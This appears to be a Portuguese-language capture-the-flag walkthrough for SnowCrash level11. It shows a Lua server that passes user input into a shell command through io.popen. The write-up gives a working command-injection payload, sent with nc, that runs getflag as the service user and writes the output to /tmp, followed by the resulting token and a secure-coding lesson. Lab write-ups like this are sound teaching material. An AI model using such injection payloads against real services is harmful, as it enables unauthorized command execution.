# SnowCrash — Level11 Walkthrough (Metodologia)

## Objetivo

Explorar **command injection** em um servidor Lua que monta um comando de shell com `io.popen()` concatenando a entrada do usuário.

Conceitos:

- leitura de script Lua
- `io.popen()` e concatenação insegura em shell
- serviço de rede já rodando com privilégio elevado
- injeção de comando via socket

---

## Reconhecimento

```bash
ls -la
```

```
-rwsr-sr-x  1 flag11  level11  668 level11.lua
```

```bash
cat level11.lua
```

```lua
#!/usr/bin/env lua
local socket = require("socket")
local server = assert(socket.bind("127.0.0.1", 5151))

function hash(pass)
  prog = io.popen("echo "..pass.." | sha1sum", "r")
  ...
end

while 1 do
  local client = server:accept()
  client:send("Password: ")
  local l, err = client:receive()
  ...
      local h = hash(l)
      if h ~= "f05d1d066fb246efe0c6f7d095f909a7a0cf34a0" then
          client:send("Erf nope..\n");
      ...
```

O ponto vulnerável:

```lua
io.popen("echo "..pass.." | sha1sum", "r")
```

A senha recebida (`pass`) é concatenada diretamente no comando de shell. Qualquer metacaractere é interpretado.

---

## O serviço já roda como flag11

A SUID em script `#!/usr/bin/env lua` é ignorada pelo kernel, mas há uma instância **já em execução** como `flag11`:

```bash
ss -ntlp | grep 5151       # 127.0.0.1:5151 LISTEN
ps aux | grep lua          # flag11 ... lua /home/user/level11/level11.lua
```

Conectando ao serviço, a injeção roda como **flag11**.

---

## A vulnerabilidade

Como `pass` entra em `echo <pass> | sha1sum`, uma entrada como:

```
$(comando)
```

executa `comando` como flag11. A saída do `getflag`, porém, vai para dentro do pipe (não volta para nós), então **exfiltramos para um arquivo** world-readable em `/tmp`.

---

## Exploração

```bash
printf '$(getflag>/tmp/f11.txt;chmod 666 /tmp/f11.txt)\n' | nc 127.0.0.1 5151
cat /tmp/f11.txt
```

Resultado:

```
Check flag.Here is your token : fa6v5ateaw21peobuub8ipe6s
```

---

## Token obtido

**Token (level12):** `fa6v5ateaw21peobuub8ipe6s`

---

## Conceito aprendido

Nunca concatene entrada do usuário em comandos de shell. Use APIs que separam comando e argumentos (sem shell) ou validação/escaping rígido. Um serviço privilegiado exposto mesmo só em `localhost` continua sendo superfície de ataque para usuários locais.
